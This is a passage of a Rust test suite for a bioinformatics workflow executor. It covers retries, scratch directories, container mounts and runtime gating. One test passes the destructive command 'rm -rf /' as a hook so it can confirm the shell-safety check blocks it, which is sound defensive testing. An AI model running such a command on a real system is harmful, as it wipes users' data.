    // attempt 1's traceback is the root cause when the last attempt dies
    // with a bare "command timed out".
    let workdir = std::env::temp_dir().join(format!("oxo-retry-log-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    std::fs::create_dir_all(&workdir).unwrap();
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.clone(),
        keep_going: false,
        retry_count: 1,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // First attempt fails with a distinctive marker; the marker file then
    // exists, so the retry succeeds.
    let rule = make_rule(
        "flaky",
        "if [ -f marker ]; then echo second_attempt_output; else echo first_attempt_traceback >&2; touch marker; exit 1; fi",
    );
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert_eq!(record.retries, 1, "one retry recorded");
    let stderr = record.stderr.unwrap_or_default();
    assert!(
        stderr.contains("first_attempt_traceback"),
        "attempt 1's stderr must survive the retry: {stderr}"
    );
    assert!(
        stderr.contains("attempt 1 (failed, retrying)"),
        "attempt boundary must be marked: {stderr}"
    );
    let stdout = record.stdout.unwrap_or_default();
    assert!(
        stdout.contains("second_attempt_output"),
        "attempt 2's stdout must be present: {stdout}"
    );
    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[tokio::test]
async fn execute_bash_only_syntax_process_substitution() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // Process substitution `<(…)` is bash-only — dash (and bash running as
    // sh) reject it with a syntax error.
    let rule = make_rule("bash_psubst", "cat <(echo bash_psubst_ok)");
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let stdout = record.stdout.unwrap_or_default();
    assert!(stdout.contains("bash_psubst_ok"), "stdout was: {stdout}");
}

#[cfg(unix)]
#[tokio::test]
async fn spawn_rule_shell_children_die_on_drop() {
    // #524: rule-side children set kill_on_drop — an aborted task dropping
    // its in-flight Command future must not orphan the OS process (the
    // abort sweep only knows about the registered main-loop pids).
    let child =
        super::process::spawn_rule_shell("sleep 30", &std::env::temp_dir(), &HashMap::new(), false)
            .unwrap();
    let pid = child.id().expect("spawned child has a pid");
    drop(child);

    // kill_on_drop delivers SIGKILL synchronously on drop; poll briefly so
    // the kernel finishes reaping before we probe.
    let mut alive = true;
    for _ in 0..20 {
        let probe = std::process::Command::new("kill")
            .args(["-0", &pid.to_string()])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status();
        match probe {
            Ok(status) if !status.success() => {
                alive = false;
                break;
            }
            _ => {}
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert!(
        !alive,
        "dropped child (pid {pid}) must be killed, still alive"
    );
}

#[cfg(unix)]
#[tokio::test]
async fn spawn_rule_shell_falls_back_to_sh_when_bash_missing() {
    // A PATH containing only a marker `sh` (no bash anywhere) must fall
    // back to sh; the marker output proves which shell actually ran.
    let tmp = std::env::temp_dir().join(format!("oxo-nobash-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp);
    std::fs::create_dir_all(&tmp).unwrap();
    std::fs::write(
        tmp.join("sh"),
        "#!/bin/sh\necho ran_through_fallback_shell\n",
    )
    .unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(tmp.join("sh"), std::fs::Permissions::from_mode(0o755)).unwrap();

    let envs = HashMap::from([("PATH".to_string(), tmp.to_string_lossy().into_owned())]);
    let child =
        super::process::spawn_rule_shell("echo fallback_ok", &std::env::temp_dir(), &envs, false)
            .unwrap();
    let output = child.wait_with_output().await.unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout).into_owned();
    assert!(
        stdout.contains("ran_through_fallback_shell"),
        "expected the sh fallback to run, stdout was: {stdout}"
    );
    let _ = std::fs::remove_dir_all(&tmp);
}

// ── rule-level scratch working directory ─────────────────────────────────

/// List entries under `<workdir>/.oxo-flow/scratch` (empty when the root
/// does not exist at all).
fn scratch_entries(workdir: &Path) -> Vec<PathBuf> {
    let root = workdir.join(".oxo-flow/scratch");
    match std::fs::read_dir(&root) {
        Ok(entries) => entries.filter_map(|e| e.ok().map(|e| e.path())).collect(),
        Err(_) => Vec::new(),
    }
}

#[test]
fn scratch_flag_defaults_false_and_parses_from_toml() {
    let plain: Rule =
        toml::from_str("name = \"t\"\nshell = \"true\"\noutput = [\"o.txt\"]").unwrap();
    assert!(!plain.scratch, "scratch must default to false");
    let enabled: Rule =
        toml::from_str("name = \"t\"\nscratch = true\nshell = \"true\"\noutput = [\"o.txt\"]")
            .unwrap();
    assert!(enabled.scratch);
}

#[tokio::test]
async fn scratch_rule_moves_outputs_back_and_cleans_up() {
    let workdir = tempfile::tempdir().unwrap();
    std::fs::write(workdir.path().join("in.txt"), "hello\n").unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_demo".to_string(),
        input: vec!["in.txt".to_string()].into(),
        output: vec!["out/data.txt".to_string()].into(),
        shell: Some("cat {input[0]} > {output[0]} && echo more >> {output[0]}".to_string()),
        scratch: true,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    // The declared output was produced inside the scratch cwd and moved
    // back to its main-workdir location.
    let out = workdir.path().join("out/data.txt");
    assert!(out.exists(), "output must land in the main workdir");
    assert_eq!(std::fs::read_to_string(&out).unwrap(), "hello\nmore\n");
    // The relative input only exists in the main workdir — succeeding
    // proves {input[0]} was rendered as an absolute path into it.
    assert!(
        scratch_entries(workdir.path()).is_empty(),
        "scratch must be removed on success"
    );
}

#[tokio::test]
async fn scratch_rule_failing_pre_exec_leaves_no_empty_scratch_dir() {
    // A pre_exec hook that exits non-zero aborts the rule before the main
    // command spawns. The hook MAY have written diagnostics, so the dir is
    // preserved (with the failure) — but a pre_exec that never spawns (or
    // a shell that fails safety validation) must not leak an empty dir.
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_prefail".to_string(),
        output: vec!["data.txt".to_string()].into(),
        pre_exec: Some("exit 3".to_string()),
        shell: Some("true".to_string()),
        scratch: true,
        ..Default::default()
    };
    let err = executor
        .execute_rule(&rule, &HashMap::new())
        .await
        .expect_err("pre_exec failure must fail the rule");
    let message = err.to_string();
    assert!(message.contains("pre_exec hook failed"), "{message}");
    assert!(
        message.contains(".oxo-flow/scratch"),
        "failure must name the preserved scratch dir: {message}"
    );
    // The hook ran (and exited 3) — the dir is preserved for debugging,
    // matching the documented lifecycle.
    assert_eq!(scratch_entries(workdir.path()).len(), 1);
}

#[tokio::test]
async fn scratch_rule_rejected_hook_leaves_no_scratch_dir() {
    // A pre_exec that fails shell-safety validation aborts before anything
    // runs — the empty scratch dir must be discarded, not leaked (the
    // "no leftover dirs on paths where the shell never started" contract).
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_blocked".to_string(),
        output: vec!["data.txt".to_string()].into(),
        pre_exec: Some("rm -rf /".to_string()),
        shell: Some("true".to_string()),
        scratch: true,
        ..Default::default()
    };
    let err = executor
        .execute_rule(&rule, &HashMap::new())
        .await
        .expect_err("blocked pre_exec must fail the rule");
    assert!(err.to_string().contains("Shell command blocked"));
    assert!(
        scratch_entries(workdir.path()).is_empty(),
        "no empty scratch dir may survive a rejected hook"
    );
}

#[tokio::test]
async fn scratch_rule_preserves_scratch_on_failure() {
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_fail".to_string(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("echo partial > data.txt && exit 1".to_string()),
        scratch: true,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Failed);
    let stderr = record.stderr.unwrap_or_default();
    assert!(
        stderr.contains(".oxo-flow/scratch"),
        "failure must point at the preserved scratch dir, stderr: {stderr}"
    );
    let entries = scratch_entries(workdir.path());
    assert_eq!(entries.len(), 1, "scratch must be kept on failure");
    let partial = entries[0].join("data.txt");
    assert!(partial.exists(), "partial output must remain in scratch");
    assert_eq!(std::fs::read_to_string(&partial).unwrap(), "partial\n");
}

#[tokio::test]
async fn scratch_rule_missing_outputs_keeps_scratch_with_path_note() {
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_noval".to_string(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("true".to_string()),
        scratch: true,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Failed);
    let stderr = record.stderr.unwrap_or_default();
    assert!(stderr.contains("output validation failed"));
    assert!(
        stderr.contains(".oxo-flow/scratch"),
        "stderr must mention the preserved scratch dir: {stderr}"
    );
    assert_eq!(scratch_entries(workdir.path()).len(), 1);
}

#[tokio::test]
async fn scratch_rule_log_lands_in_main_workdir() {
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_log".to_string(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("echo run > data.txt 2> {log}".to_string()),
        log: Some("logs/run.log".to_string()),
        scratch: true,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    // {log} renders absolute so the log survives scratch cleanup.
    assert!(workdir.path().join("logs/run.log").exists());
    assert!(workdir.path().join("data.txt").exists());
    assert!(scratch_entries(workdir.path()).is_empty());
}

#[tokio::test]
async fn scratch_rule_skips_when_outputs_fresh_without_scratch() {
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_fresh".to_string(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("echo x > data.txt".to_string()),
        scratch: true,
        ..Default::default()
    };
    let first = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(first.status, JobStatus::Success);
    assert!(workdir.path().join("data.txt").exists());
    let second = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(second.status, JobStatus::Skipped);
    assert!(
        scratch_entries(workdir.path()).is_empty(),
        "a fresh-skip must not create scratch dirs"
    );
}

#[tokio::test]
async fn non_scratch_rule_never_creates_scratch() {
    let workdir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "plain_demo".to_string(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("echo x > data.txt".to_string()),
        scratch: false,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(workdir.path().join("data.txt").exists());
    assert!(
        scratch_entries(workdir.path()).is_empty(),
        "non-scratch rules must never create scratch dirs"
    );
}

#[test]
fn scratch_render_inputs_absolute_outputs_relative() {
    let rule = Rule {
        name: "r".to_string(),
        input: vec!["reads/{sample}.fq".to_string()].into(),
        output: vec!["out/{sample}.sam".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert("sample".to_string(), "S1".to_string());
    let rendered = render_shell_command_in_scratch(
        "bwa mem {input[0]} > {output[0]}",
        &rule,
        &values,
        Path::new("/data/work"),
        TEST_LIMITS,
    );
    assert_eq!(rendered, "bwa mem /data/work/reads/S1.fq > out/S1.sam");
    // Non-scratch rendering keeps relative input paths.
    let plain = render_shell_command(
        "bwa mem {input[0]} > {output[0]}",
        &rule,
        &values,
        TEST_LIMITS,
    );
    assert_eq!(plain, "bwa mem reads/S1.fq > out/S1.sam");
}

#[test]
fn scratch_docker_wrapper_mounts_scratch_and_switches_cwd() {
    let workdir = Path::new("/data/work");
    let scratch = Path::new("/data/work/.oxo-flow/scratch/demo-1-0");
    let wrapped = "docker run --rm --user $(id -u):$(id -g) -v /data/work:/data/work -w /data/work ubuntu:24.04 sh -c 'bwa mem reads.fq > data.txt'";
    let fixed = fixup_container_wrapper(wrapped, "docker", workdir, scratch);
    assert!(
        fixed.contains(
            "-v /data/work:/data/work -v /data/work/.oxo-flow/scratch/demo-1-0:/data/work/.oxo-flow/scratch/demo-1-0"
        ),
        "fixed: {fixed}"
    );
    assert!(
        fixed.contains("-w /data/work/.oxo-flow/scratch/demo-1-0"),
        "fixed: {fixed}"
    );
    // The user command is never rewritten.
    assert!(fixed.ends_with("sh -c 'bwa mem reads.fq > data.txt'"));
}

#[test]
fn scratch_fixup_handles_the_quoted_backend_wrapper() {
    // The container backends single-quote host paths (`-v '/a b':'/a b'`);
    // matching only the unquoted form made the fixup no-op for every real
    // wrapper, silently dropping the scratch bind (and the -w switch).
    use crate::environment::{DockerBackend, EnvironmentBackend, SingularityBackend};

    let dir = tempfile::Builder::new()
        .prefix("oxo scratch test")
        .tempdir_in(std::env::current_dir().unwrap())
        .unwrap();
    let workdir = dir.path().to_path_buf();
    let scratch = workdir.join(".oxo-flow/scratch/demo-1-0");
    let w = workdir.display().to_string();
    let s = scratch.display().to_string();

    let wrapped = DockerBackend
        .wrap_command(
            "bwa mem reads.fq > data.txt",
            "ubuntu:24.04",
            None,
            &workdir,
        )
        .unwrap();
    let fixed = fixup_container_wrapper(&wrapped, "docker", &workdir, &scratch);
    assert!(
        fixed.contains(&format!("-v '{w}':'{w}' -v '{s}':'{s}'")),
        "scratch mount must be added in the quoted form: {fixed}"
    );
    assert!(fixed.contains(&format!("-w '{s}'")), "fixed: {fixed}");

    let wrapped = SingularityBackend::new()
        .wrap_command("bwa mem reads.fq > data.txt", "ubuntu.sif", None, &workdir)
        .unwrap();
    let fixed = fixup_container_wrapper(&wrapped, "singularity", &workdir, &scratch);
    assert!(
        fixed.contains(&format!("--bind '{w}':'{w}' --bind '{s}':'{s}'")),
        "scratch bind must be added in the quoted form: {fixed}"
    );
}

#[test]
fn scratch_singularity_wrapper_adds_scratch_bind() {
    let workdir = Path::new("/data/work");
    let scratch = Path::new("/data/work/.oxo-flow/scratch/demo-1-0");
    let wrapped = "singularity exec --bind /data/work:/data/work ubuntu.sif sh -c 'bwa mem reads.fq > data.txt'";
    let fixed = fixup_container_wrapper(wrapped, "singularity", workdir, scratch);
    assert!(
        fixed.contains(
            "--bind /data/work:/data/work --bind /data/work/.oxo-flow/scratch/demo-1-0:/data/work/.oxo-flow/scratch/demo-1-0"
        ),
        "fixed: {fixed}"
    );
    assert!(fixed.ends_with("sh -c 'bwa mem reads.fq > data.txt'"));
}

#[test]
fn scratch_wrapper_fixup_leaves_host_wrappers_untouched() {
    let wrapped = "conda run -n bio bash -c 'bwa mem reads.fq > data.txt'";
    let fixed = fixup_container_wrapper(
        wrapped,
        "conda",
        Path::new("/data/work"),
        Path::new("/data/work/.oxo-flow/scratch/demo"),
    );
    assert_eq!(fixed, wrapped);
}

#[tokio::test]
async fn scratch_rule_pre_exec_runs_in_scratch_with_absolute_inputs() {
    let workdir = tempfile::tempdir().unwrap();
    std::fs::write(workdir.path().join("in.txt"), "hi\n").unwrap();
    let config = ExecutorConfig {
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "scratch_pre".to_string(),
        input: vec!["in.txt".to_string()].into(),
        output: vec!["data.txt".to_string()].into(),
        shell: Some("cat {input[0]} > {output[0]}".to_string()),
        // `test -f {input[0]}` only passes when the input renders absolute
        // (the file lives in the main workdir, the cwd is the scratch).
        pre_exec: Some("test -f {input[0]}".to_string()),
        scratch: true,
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(workdir.path().join("data.txt").exists());
    assert!(scratch_entries(workdir.path()).is_empty());
}

#[tokio::test]
async fn runtime_when_gate_consumes_producer_output() {
    // Issue #282 end-to-end: a consumer's data-dependent `when` gate reads
    // files its producer wrote earlier in THIS run's workdir. Planning
    // defers on the missing files (both consumer instances kept); execution
    // judges real content — S1 (2 records) clears a threshold of 1, S2
    // (10 records) fails one of 50 — and every verdict lands in the
    // checkpoint for later config-change replay.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("raw")).unwrap();
    std::fs::write(
        dir.path().join("raw/S1.fq"),
        "@r1\nACGT\n+\nIIII\n@r2\nTGCA\n+\nIIII\n",
    )
    .unwrap();
    let mut s2 = String::new();
    for i in 0..10 {
        s2.push_str(&format!("@r{i}\nACGT\n+\nIIII\n"));
    }
    std::fs::write(dir.path().join("raw/S2.fq"), s2).unwrap();
    let workflow_path = dir.path().join("gate.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gate"

        [config]
        min_reads = 5

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[rules]]
        name = "trim"
        input = ["raw/{sample}.fq"]
        output = ["trimmed/{sample}.fq"]
        shell = "cp {input[0]} {output[0]}"

        [[rules]]
        name = "filter"
        input = ["trimmed/{sample}.fq"]
        output = ["filtered/{sample}.fq"]
        when = "reads_count('trimmed/{sample}.fq') > config.min_reads"
        shell = "cp {input[0]} {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = crate::config::WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    // Plan time: trimmed/ outputs do not exist yet, so the gate defers and
    // BOTH consumer instances survive planning.
    for name in ["filter_cohort_S1", "filter_cohort_S2"] {
        assert!(
            config.rules.iter().any(|r| r.name == name),
            "{name} must survive planning (deferred gate)"
        );
    }

    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(CheckpointState::new()));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        dry_run: false,
        ..Default::default()
    });

    // Producers run first — plain copies, no gate.
    for sample in ["S1", "S2"] {
        let instance = config
            .rules
            .iter()
            .find(|r| r.name == format!("trim_cohort_{sample}"))
            .unwrap();
        let wildcards = HashMap::from([("sample".to_string(), sample.to_string())]);
        let record = executor
            .execute_rule_with_config(instance, &wildcards, &HashMap::new())
            .await
            .unwrap();
        assert_eq!(record.status, JobStatus::Success, "trim {sample}");
        assert!(dir.path().join(format!("trimmed/{sample}.fq")).exists());
    }

    // S1: 2 records clear the threshold of 1 → the consumer executes.
    let mut loose = HashMap::new();
    loose.insert("min_reads".to_string(), toml::Value::Integer(1));
    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "filter_cohort_S1")
        .unwrap();
    let wildcards_s1 = HashMap::from([("sample".to_string(), "S1".to_string())]);
    let record = executor
        .execute_rule_with_config(s1, &wildcards_s1, &loose)
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Success, "filter S1 passes gate");
    assert!(dir.path().join("filtered/S1.fq").exists());

    // S2: 10 records vs a threshold of 50 → the gate prunes at execution
    // time (Skipped, no output produced).
    let mut strict = HashMap::new();
    strict.insert("min_reads".to_string(), toml::Value::Integer(50));
    let s2 = config
        .rules
        .iter()
        .find(|r| r.name == "filter_cohort_S2")
        .unwrap();
    let wildcards_s2 = HashMap::from([("sample".to_string(), "S2".to_string())]);
    let record = executor
        .execute_rule_with_config(s2, &wildcards_s2, &strict)
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Skipped, "filter S2 fails gate");
    assert!(!dir.path().join("filtered/S2.fq").exists());

    // Both verdicts are recorded for config-change replay.
    let ck = checkpoint.lock().await;
    assert_eq!(ck.when_verdicts.get("filter_cohort_S1"), Some(&true));
    assert_eq!(ck.when_verdicts.get("filter_cohort_S2"), Some(&false));
    // Issue #690: a when-false verdict prunes any stale failed_rules entry —
    // a rule the gate skipped must never linger in the failed set.
    assert!(!ck.failed_rules.contains("filter_cohort_S2"));
}

#[tokio::test]
async fn when_false_verdict_drops_stale_failure_record() {
    // Issue #690: a rule failed for real in an earlier run (gate true),
    // then a config flip turned the gate false. The executor's when-false
    // branch must drop the stale failure record — the same way
    // mark_completed removes from failed_rules — so `status` stops
    // rendering the rule as ✗ Failed forever.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("raw")).unwrap();
    std::fs::write(dir.path().join("raw/S1.fq"), "@r1\nACGT\n+\nIIII\n").unwrap();
    let workflow_path = dir.path().join("gate.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gate"

        [config]
        min_reads = 5

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[rules]]
        name = "filter"
        input = ["raw/{sample}.fq"]
        output = ["filtered/{sample}.fq"]
        when = "reads_count('raw/{sample}.fq') > config.min_reads"
        shell = "cp {input[0]} {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = crate::config::WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    // Dirty legacy checkpoint: the rule failed for real earlier, and the
    // verdict map already reflects the flipped gate.
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(CheckpointState {
        failed_rules: ["filter_cohort_S1".to_string()].into_iter().collect(),
        when_verdicts: [("filter_cohort_S1".to_string(), true)]
            .into_iter()
            .collect(),
        ..CheckpointState::new()
    }));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        dry_run: false,
        ..Default::default()
    });

    // Threshold 50 vs 1 record → the gate evaluates false at execution time.
    let mut overrides = HashMap::new();
    overrides.insert("min_reads".to_string(), toml::Value::Integer(50));
    let instance = config
        .rules
        .iter()
        .find(|r| r.name == "filter_cohort_S1")
        .unwrap();
    let wildcards = HashMap::from([("sample".to_string(), "S1".to_string())]);
    let record = executor
        .execute_rule_with_config(instance, &wildcards, &overrides)
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Skipped, "gate is false now");

    let ck = checkpoint.lock().await;
    assert!(
        !ck.failed_rules.contains("filter_cohort_S1"),
        "stale failure record must be dropped when the gate flips false"
    );
    assert_eq!(ck.when_verdicts.get("filter_cohort_S1"), Some(&false));
}

#[tokio::test]
async fn when_false_verdict_clears_spawn_time_running_mark() {
    // Issue #747: run.rs persists a `running` mark for every submitted
    // rule before the executor evaluates the when-gate (issue #685 ask 3).
    // A when-false skip is terminal — the mark must not outlive it, or the
    // web status poll (which trusts the persisted running set, issue #734)
    // renders a phantom Running node for a rule that never executed.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("raw")).unwrap();
    std::fs::write(dir.path().join("raw/S1.fq"), "@r1\nACGT\n+\nIIII\n").unwrap();
    let workflow_path = dir.path().join("gate.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "gate"

        [config]
        min_reads = 5

        [[sample_groups]]
        name = "cohort"
        samples = ["S1"]

        [[rules]]
        name = "filter"
        input = ["raw/{sample}.fq"]
        output = ["filtered/{sample}.fq"]
        when = "reads_count('raw/{sample}.fq') > config.min_reads"
        shell = "cp {input[0]} {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = crate::config::WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();

    // Mirror the spawn-time state: run.rs already persisted the running
    // mark before the executor ever sees the rule; also seed the durable
    // interrupted marker left by a previous crash/reconciliation.
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(CheckpointState {
        running: ["filter_cohort_S1".to_string()].into_iter().collect(),
        interrupted_rules: ["filter_cohort_S1".to_string()].into_iter().collect(),
        ..CheckpointState::new()
    }));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        dry_run: false,
        ..Default::default()
    });

    let mut overrides = HashMap::new();
    overrides.insert("min_reads".to_string(), toml::Value::Integer(50));
    let instance = config
        .rules
        .iter()
        .find(|r| r.name == "filter_cohort_S1")
        .unwrap();
    let wildcards = HashMap::from([("sample".to_string(), "S1".to_string())]);
    let record = executor
        .execute_rule_with_config(instance, &wildcards, &overrides)
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Skipped, "gate is false");

    let ck = checkpoint.lock().await;
    assert!(
        !ck.running.contains("filter_cohort_S1"),
        "terminal when-false skip must clear the spawn-time running mark"
    );
    assert!(
        ck.interrupted_rules.is_empty(),
        "terminal when-false skip clears the transient interrupted marker"
    );
    assert!(
        ck.transient_unsettled_rule_names().is_empty(),
        "status/wait/resume display views must not show the skipped rule as running"
    );
    assert!(
        ck.rerun_required.contains("filter_cohort_S1") && ck.was_interrupted("filter_cohort_S1"),
        "untrusted outputs keep the durable rerun veto after a when-false skip"
    );
    assert_eq!(ck.when_verdicts.get("filter_cohort_S1"), Some(&false));
}
#[tokio::test]
async fn optional_inputs_missing_skip_clears_unsettled_markers() {
    // Issue #1630 review: an optional rule skipped because its inputs are
    // absent is a terminal verdict — both the live running mark and the
    // durable interrupted marker must be cleared.
    let dir = tempfile::tempdir().unwrap();
    let config = crate::config::WorkflowConfig::parse(
        r#"
[workflow]
name = "optional-skip"

[[rules]]
name = "opt"
input = ["missing.txt"]
output = ["out.txt"]
optional = true
shell = "cp {input[0]} {output[0]}"
"#,
    )
    .unwrap();
    let rule = config.get_rule("opt").unwrap();
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(CheckpointState {
        running: ["opt".to_string()].into_iter().collect(),
        interrupted_rules: ["opt".to_string()].into_iter().collect(),
        ..CheckpointState::new()
    }));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        dry_run: false,
        ..Default::default()
    });
    let record = executor.execute_rule(rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Skipped);
    assert_eq!(
        record.skip_reason.as_deref(),
        Some("optional inputs missing")
    );
    let ck = checkpoint.lock().await;
    assert!(
        !ck.is_running("opt"),
        "optional-missing skip clears running"
    );
    assert!(
        ck.interrupted_rules.is_empty() && ck.transient_unsettled_rule_names().is_empty(),
        "optional-missing skip clears transient interrupted state"
    );
    assert!(
        ck.rerun_required.contains("opt") && ck.was_interrupted("opt"),
        "optional-missing skip keeps the durable rerun veto for untrusted outputs"
    );
}

#[tokio::test]
async fn meta_when_gate_runs_se_and_skips_pe_instances() {
    // methylseq-style endedness gate driven by the sample metadata table
    // (issue #227 item 2): `single_end_mode = false` and a per-sample
    // `endedness` column — SE instances execute, PE instances skip, and a
    // sample with NO metadata row also skips (its placeholder rendered
    // empty, so the `== 'SE'` predicate evaluated false).
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("raw")).unwrap();
    for sample in ["SE1", "PE1", "X1"] {
        std::fs::write(
            dir.path().join(format!("raw/{sample}_R1.fastq.gz")),
            "reads",
        )
        .unwrap();
    }
    std::fs::write(
        dir.path().join("samples.tsv"),
        "sample\tendedness\nSE1\tSE\nPE1\tPE\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("methyl.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "methyl"
        metadata_file = "samples.tsv"

        [config]
        single_end_mode = false

        [[sample_groups]]
        name = "control"
        samples = ["SE1", "PE1", "X1"]

        [[rules]]
        name = "trim"
        input = ["raw/{sample}_R1.fastq.gz"]
        output = ["trimmed/{sample}.fq"]
        when = "config.single_end_mode || {meta.endedness} == 'SE'"
        shell = "cp {input[0]} {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = crate::config::WorkflowConfig::from_file(&workflow_path).unwrap();
    config.expand_wildcards().unwrap();
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        ..Default::default()
    });
    let mut typed_config = HashMap::new();
    typed_config.insert("single_end_mode".to_string(), toml::Value::Boolean(false));
    let wildcard_values = HashMap::new();

    let se1 = config
        .rules
        .iter()
        .find(|r| r.name == "trim_control_SE1")
        .expect("SE1 instance");
    let record = executor
        .execute_rule_with_config(se1, &wildcard_values, &typed_config)
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(dir.path().join("trimmed/SE1.fq").exists());

    // PE1 and X1 are pruned at PLAN time (gate false / missing row), so
    // the expansion matches the runtime verdict exactly — the executor
    // never sees phantom instances. The kept instance's baked `when` is
    // still re-checked at execution time (SE1 ran above).
    assert!(
        config
            .rules
            .iter()
            .all(|r| r.name != "trim_control_PE1" && r.name != "trim_control_X1"),
        "gated instances must not survive planning"
    );
}

#[test]
fn runtime_comparisons_keep_decimals() {
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("qc.txt"),
        "rate 92.7\nsmall 1.5e-3\ncount 92\nbig 9007199254740993\nbad nan\n",
    )
    .unwrap();
